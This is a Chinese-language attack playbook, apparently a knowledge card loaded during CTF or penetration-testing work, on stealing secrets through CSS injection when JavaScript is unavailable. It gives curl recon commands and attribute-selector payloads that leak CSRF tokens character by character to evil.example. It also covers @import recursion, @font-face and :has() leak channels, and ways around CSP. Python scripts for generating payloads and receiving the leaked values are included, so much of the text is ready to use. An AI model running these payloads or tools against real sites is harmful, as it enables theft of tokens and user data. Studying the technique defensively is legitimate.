---
title: CSS 注入外带：无 JS 场景下的数据外渗
categories: ["web"]
topics: ["CSS 注入", "属性选择器爆破", "@font-face 连字", ":has() 侧信道", "无 JS 外带"]
signals: ["css injection", "background:url 外带", "@font-face", "attribute selector", "style 注入"]
load_when: 能控制页面 CSS（style 块/属性/变量）但无法执行 JS，且秘密值出现在 HTML 属性中时加载
---

# CSS 注入外带：无 JS 场景下的数据外渗

> **适用版本**：现代浏览器（Chrome / Firefox / Safari）均支持属性选择器与 `@font-face`；`:has()`、`unicode-range`、CSS 嵌套的支持边界以目标环境实测为准
> **最后更新**：2026-12-05
> **覆盖**：属性选择器逐字符爆破、`@import` 递归、`@font-face` 连字、`:has()`、无 JS 场景与 CSP 的关系
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：页面允许你控制一段 CSS（`<style>` 内的文本、`style="..."` 属性、CSS 自定义属性值、或者可控的 `.css` 文件内容），而核心秘密出现在 DOM 属性里（`<input value="csrf-token">`、`<meta content="...">`、`data-*`）。CSS 注入不是 XSS，但在「无 JS」或「CSP 严格」的场景里，它是唯一还能把数据搬出域的通道。

**5 分钟命令清单**

```bash
export T='https://target.example/?theme='
# 1) 找可控 CSS 位置
curl -s "$T" | grep -nE '<style|style="|\.css"' | head -20
# 2) 语法逃逸：} { ; 是否被原样回显
curl -s "$T%7Dbody%7Bbackground:red%7D" | grep -n 'background:red'
# 3) 找候选秘密属性
curl -s "$T" | grep -nE '(value|content|data-[a-z-]+)="[^"]{4,}"' | head -30
# 4) CSP 决定外带出口（img-src / font-src / style-src）
curl -sI "$T" | grep -i 'content-security-policy'
# 5) 架接收端，观察命中路径
python3 -m http.server 8000 --bind 0.0.0.0
```

| 现象 | 推断 |
| --- | --- |
| `}` `{` 原样回显 | 可闭合现有规则，注入任意选择器，自由度最高 |
| `<` `>` 被转义但 `{};` 保留 | 只能往已有 `<style>` 块里插，或走 `style` 属性 |
| CSP 有 `style-src 'self'` 且无 `unsafe-inline` | 内联 style 被拦，找 `style-src-elem` 放行的同源 CSS 端点 |
| `img-src` 允许任意 `https:` | `background:url(...)` 可直接外带 |
| `default-src 'self'` 且无 `img-src` | 外带只能打同源，借开放重定向或静态资源的 404 日志 |
| 秘密在 JS 变量而非属性里 | CSS 够不到，需要先找到把值写回 DOM 的渲染路径 |

## 核心知识点

### 1. 三种注入面与语法边界

- `<style>` 块内：自由度最高，可写 `@import`、`@font-face`、任意选择器。
- `style="..."` 属性：只能写声明（`prop: value;`），但 `background:url(...)`、`list-style-image:url(...)` 已足够外带；`@import` 在属性里无效。
- CSS 自定义属性：`--x: <注入点>`，再用 `var(--x)` 引用；注意值里的 `;` 会提前结束声明。

```html
<style>/* 注入点 */</style>
<div style="color:red; /* 注入点 */"></div>
<div style="--leak: /* 注入点 */"></div>
```

关键语法：CSS 里 `;` 结束一条声明、`}` 结束一条规则。只要能控制 `}`，就能跳出现有规则另起炉灶。

### 2. 属性选择器逐字符爆破（核心手法）

```css
input[name="csrf"][value^="a"] { background: url(//evil.example/hit?a); }
input[name="csrf"][value^="b"] { background: url(//evil.example/hit?b); }
```

- 运算符：`^=` 前缀、`$=` 后缀、`*=` 包含、`=` 精确。
- 渐进式收敛：已知前缀 `P`，就发 `[value^="P" + c]` 的 36+ 组，命中哪个字符就把 `P` 更新成 `P+c`。
- 目标属性任意：`value`、`content`（meta）、`href`、`data-token`，甚至 `id` 本身。
- 终止条件：每轮无命中（值已取完），或值长度已知时数满 n 位。
- 渲染前提：`background:url()` 只有在元素**产生盒子**时才会发请求；`display:none` 的元素不渲染，很可能不发（需实测，稳妥做法是先确认元素可见）。

### 3. `@import` 递归：绕过长度限制与状态推进

单次注入点常常只有几十字节，用 `@import` 把真正的探测表放在攻击者服务器上：

```css
@import url(//evil.example/s.css?p=known);
```

服务端按 `p` 生成下一层样式表：

```css
@import url(//evil.example/s.css?p=known);   /* @import 必须在最前 */
input[value^="knowna"] { background: url(//evil.example/hit?knowna) }
input[value^="knownb"] { background: url(//evil.example/hit?knownb) }
```

- `@import` 必须位于样式表开头（在其他规则之前），写错顺序会被忽略——这是最常见的失败原因。
- 递归本身只是「多拉一层 CSS」，如果要做到「按已泄露字符推进下一轮」，需要服务端在收到命中请求前**挂起**下一层的响应（长轮询式），依赖时序，成功率需实测。
- 更稳的工程化做法：让攻击者控制的一页反复触发注入（或让目标页面重新渲染），用多轮短请求收敛，而不是指望单页内的状态机。

### 4. `@font-face` + `unicode-range` / 连字

```css
@font-face {
  font-family: leak;
  src: url(//evil.example/f?c=a);
  unicode-range: U+0061;          /* 只覆盖字符 a */
}
.secret { font-family: leak, monospace; }
```

- 浏览器只有在文本真正用到该 `unicode-range` 内的字符时，才去下载字体文件，于是「请求了 `?c=a`」就等于「文本里出现过 `a`」。
- 把秘密搬进文本节点需要 `content: attr(value)` 之类的手段（`::before`/`::after` + `attr()`），并非所有元素形态都支持（表单控件上的伪元素在各引擎表现不一，需实测）。
- 连字（ligature）方向：自定义字体把 `ab` 合成一个字形，配合 `unicode-range` 可以一次探测多字符组合；也可用字形宽度差异做无网络出口下的侧信道（测量文本宽度变化）。这类技巧对字体的构造要求高，建议先用单字符版本验证通路。

### 5. `:has()` 与结构性选择器

```css
form:has(input[value^="a"]) { background: url(//evil.example/has-a); }
div:has(> input[value="x"]) ~ p { border-image: url(//evil.example/x); }
```

- `:has()` 让「祖先/兄弟方向」的间接匹配成为可能，用于目标元素本身不好选中、或需要表达「页面里存在某状态」的场景。
- 也可以用来探测 DOM 结构本身（某个元素是否存在、是否存在某属性），信息量低但有时是关键一步。
- 支持度：近两年的浏览器都已支持，但目标环境（尤其是内嵌 WebView、邮件客户端）必须实测。

### 6. 无 JS 场景、CSP 与外带出口的对应关系

| 指令 | 影响的 CSS 能力 |
| --- | --- |
| `style-src` | `<style>` 块、`style=` 属性、`@import` 的加载 |
| `img-src` | `url()` 发起的图片请求（`background`、`list-style-image`、`border-image`、`cursor`） |
| `font-src` | `@font-face` 的字体下载 |
| `connect-src` | 与 CSS 无关（CSS 不发起 fetch） |

因此「CSP 很严但 `img-src` 开了」的场景下，CSS 外带照样成立；反过来 `img-src 'none'` 会直接掐掉最常用的出口，此时只剩同源请求、`@font-face`（受 `font-src`）、或纯侧信道（布局/滚动条）。

### 7. 秘密必须落在属性/文本里才可读

CSS 看不到 JS 变量、看不到 HTTP-only Cookie、看不到 `input` 的实时输入值（`value` 属性与 `input.value` 属性是两回事：属性选择器匹配的是 **HTML 属性**，不是 DOM 属性）。这条决定了什么场景下这条链成立：

- 成立：服务端渲染把 token 写进 `value="..."`、`data-*`、`content="..."`。
- 不成立：token 由 JS 在运行时赋给 `input.value`（属性未变）、存在 `localStorage`、只在内存里。

## 攻击链与解题流程

### Step 1 定位可控 CSS 点与目标属性

**目的**：确认注入面自由度和秘密所在属性，决定后续手法。
**命令**：

```bash
curl -s "$T" > /tmp/p.html
grep -nE '<style|style="|\.css"' /tmp/p.html | head
grep -nE '(value|content|data-[a-z-]+)="[^"]{6,}"' /tmp/p.html | head -30
```

**前提**：有 HTML 注入点，或某个参数被拼进样式内容。
**失败分支**：`}` 被转义 → 退回 `style` 属性注入；连属性都进不去 → 检查是否有可控的 `.css` 静态文件或主题接口。

### Step 2 验证外带通道

**目的**：先确认「能发请求」，再谈发什么。
**命令**：

```bash
curl -s "$T%7D.a%7Bbackground:url(//127.0.0.1:8000/ping)%7D" > /tmp/x.html
grep -n 'ping' /tmp/x.html
# 浏览器打开页面，观察 8000 端口是否收到 /ping
```

**前提**：CSP 的 `img-src` 允许目标域。
**失败分支**：无请求 → 依次排查（元素是否可见、CSP 是否拦、CSS 是否被过滤、`url()` 是否被清洗）。

### Step 3 单字符证明（proof of concept）

**目的**：用最小 payload 证明「属性值可被断言」，通常只需泄露一个已知字符。
**命令**：

```css
input[name="csrf"][value^="a"] { background: url(//127.0.0.1:8000/known-a); }
```

**前提**：知道 token 首字符，或先跑一轮 36 个候选。
**失败分支**：36 个都没命中 → 属性名/选择器写错，或目标属性不是你在看的那个（用 devtools 的「Copy element」核对）。

### Step 4 自动化逐字符爆破

**目的**：把单字符验证扩展成完整值提取。
**命令**：

```bash
# 生成 36 组候选，交给注入点；每轮把命中字符追加到前缀
python3 css_exfil.py gen --prefix "$P" --attr value --out /tmp/css.txt
```

**前提**：注入点可重复提交，接收端能记录路径。
**失败分支**：命中过多（同一前缀命中多个字符）→ 说明值里有重复结构或选择器写得太宽，收紧 `name`/`type` 条件；命中过少 → 检查字符集（大小写、数字、`=_-.`）。

### Step 5 处理长度、CSP 与时序并收敛

**目的**：让链条在真实约束下跑完。
**命令**：

```bash
# 观察是否有 @import 被拦、请求是否被 CSP 拒
curl -sI "$T" | grep -i content-security-policy
```

**前提**：知道注入长度上限与 CSP 指令。
**失败分支**：payload 超长 → 用 `@import` 把负载搬到外部；`img-src` 被限 → 换同源出口或 `font-src`；单页内状态推进失败 → 改为多轮重放（脚本反复提交注入）。

## 常见变体与绕过

- 引号与反斜杠：属性值含 `"` 时用 CSS 转义 `[value^="a\""]`；含反斜杠要写 `\\`。
- 空值探测：`[value^=""]` 恒真，用来确认「选择器确实生效」，是所有爆破的第一条 debug 规则。
- 出口替换：`list-style-image`、`border-image`、`cursor`、`mask-image`、`filter: url()` 都能发请求，受 `img-src` 约束但清洗规则常常漏掉。
- 同源跳板：当 `img-src 'self'` 时，找同源的开放重定向、404 日志、图片代理把请求导出去。
- CSS 变量注入：`--leak: url(...)` 拼进 `var()`，绕过对属性名的关键字黑名单。
- 多注入点拼接：把长 payload 拆到多个可控字段，靠 CSS 容错把片段接起来。
- 纯侧信道：`@font-face` 改变字宽导致布局位移，配合 `scrollbar` 或 `:target` 做无网络出口的推断（信息量低，需实测）。
- 邮件模板：HTML 邮件里 CSS 注入是常见题面，外带出口常被邮件代理改写，需先确认代理是否重写 `url()`。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 备注 |
| --- | --- | --- |
| curl 8.x | 注入与回显核对 | `--data-urlencode` 减少手写编码 |
| python3 | 生成候选与收敛逻辑 | 只用标准库即可 |
| 任意 HTTP 接收端 | 记录命中路径 | 生产环境用带日志的最小服务 |
| Chrome DevTools | 校验选择器是否命中 | 用 `document.querySelector` 复核 |
| 字体工具（如 fontTools） | 构造连字字体 | 需实测目标浏览器行为 |

### 候选生成与收敛脚本

```python
# css_exfil.py: 生成属性选择器候选，并按命中结果推进前缀
import sys, argparse

CHARS = "abcdefghijklmnopqrstuvwxyz0123456789-_"

def gen(prefix, attr, tpl="input[name=csrf][value^=\"{v}\"]{{background:url({u}/{v})}}"):
    lines = []
    for c in CHARS:
        v = prefix + c
        lines.append(tpl.format(v=v, u="//evil.example/hit"))
    return "\n".join(lines)

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("cmd", choices=["gen"])
    ap.add_argument("--prefix", default="")
    ap.add_argument("--attr", default="value")
    a = ap.parse_args()
    print(gen(a.prefix, a.attr))
```

### 接收端（最小可用）

```python
# sink.py: 记录命中并把「当前前缀」持久化到文件，供下一轮生成
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, unquote
from pathlib import Path

PREFIX = Path("prefix.txt")

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        p = unquote(urlparse(self.path).path.strip("/"))
        if p.startswith("hit/"):
            PREFIX.write_text(p[4:], encoding="utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "image/gif")
        self.end_headers()
        self.wfile.write(b"GIF89a")
    def log_message(self, *a):
        pass

HTTPServer(("0.0.0.0", 8000), H).serve_forever()
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 DOM 属性当 HTML 属性 | 选择器永不命中 | devtools 里看元素标签原文，`value="x"` 是否真实存在 |
| 目标元素 `display:none` | 选择器正确但无请求 | 先加 `position:fixed;opacity:0` 之类让其产生盒子再测 |
| `@import` 不在最前 | 整段样式被忽略 | 把 `@import` 移到文件第一行 |
| CSP 静默拦截 | 请求一个都不到 | Console 查 `Refused to load` 与具体指令 |
| 字符集不全 | 爆破在中途停滞 | 加上 `!` `@` `#` 等符号再跑一轮 |
| 选择器过宽 | 一轮命中多个字符 | 加 `[name=...]`、`[type=hidden]` 收紧 |
| 误以为能读到 JS 变量 | 无论怎么构造都无命中 | 确认秘密是否真的渲染进 HTML 属性 |

## 进阶方向

- `:has()` 深链：`body:has(form > input[value^="a"])` 之类，把选择面扩到整页状态。
- 连字字体工程：一次探测 2–3 个字符，把请求数从 36×n 降到 36×n/k，适合有速率限制的场景。
- 时序侧信道：无网络出口时，用布局/滚动条变化推断字符，配合像素级截图比对。
- 与 mXSS / DOM clobbering 组合：先用 CSS 注入确认选择器可行，再借 DOM 写入把秘密搬进可读位置。
- 长 payload 工程化：多注入点 + `@import` 链 + 服务端状态机，把 36 进制爆破压到最少往返。

## 参考来源

1. PortSwigger — Exploiting CSS injection — https://portswigger.net/web-security/cross-site-scripting/exploiting-css-injection（访问于 2026-12-05）
2. MDN — Attribute selectors — https://developer.mozilla.org/en-US/docs/Web/CSS/Attribute_selectors（访问于 2026-12-05）
3. MDN — @font-face — https://developer.mozilla.org/en-US/docs/Web/CSS/@font-face（访问于 2026-12-05）
4. MDN — unicode-range — https://developer.mozilla.org/en-US/docs/Web/CSS/@font-face/unicode-range（访问于 2026-12-05）
5. MDN — :has() — https://developer.mozilla.org/en-US/docs/Web/CSS/:has（访问于 2026-12-05）
6. W3C — CSS Fonts Module Level 4 — https://www.w3.org/TR/css-fonts-4/（访问于 2026-12-05）
7. W3C — CSS Conditional Rules Module Level 3（@import / @supports） — https://www.w3.org/TR/css-conditional-3/（访问于 2026-12-05）
8. W3C — Content Security Policy Level 3 — https://www.w3.org/TR/CSP3/（访问于 2026-12-05）
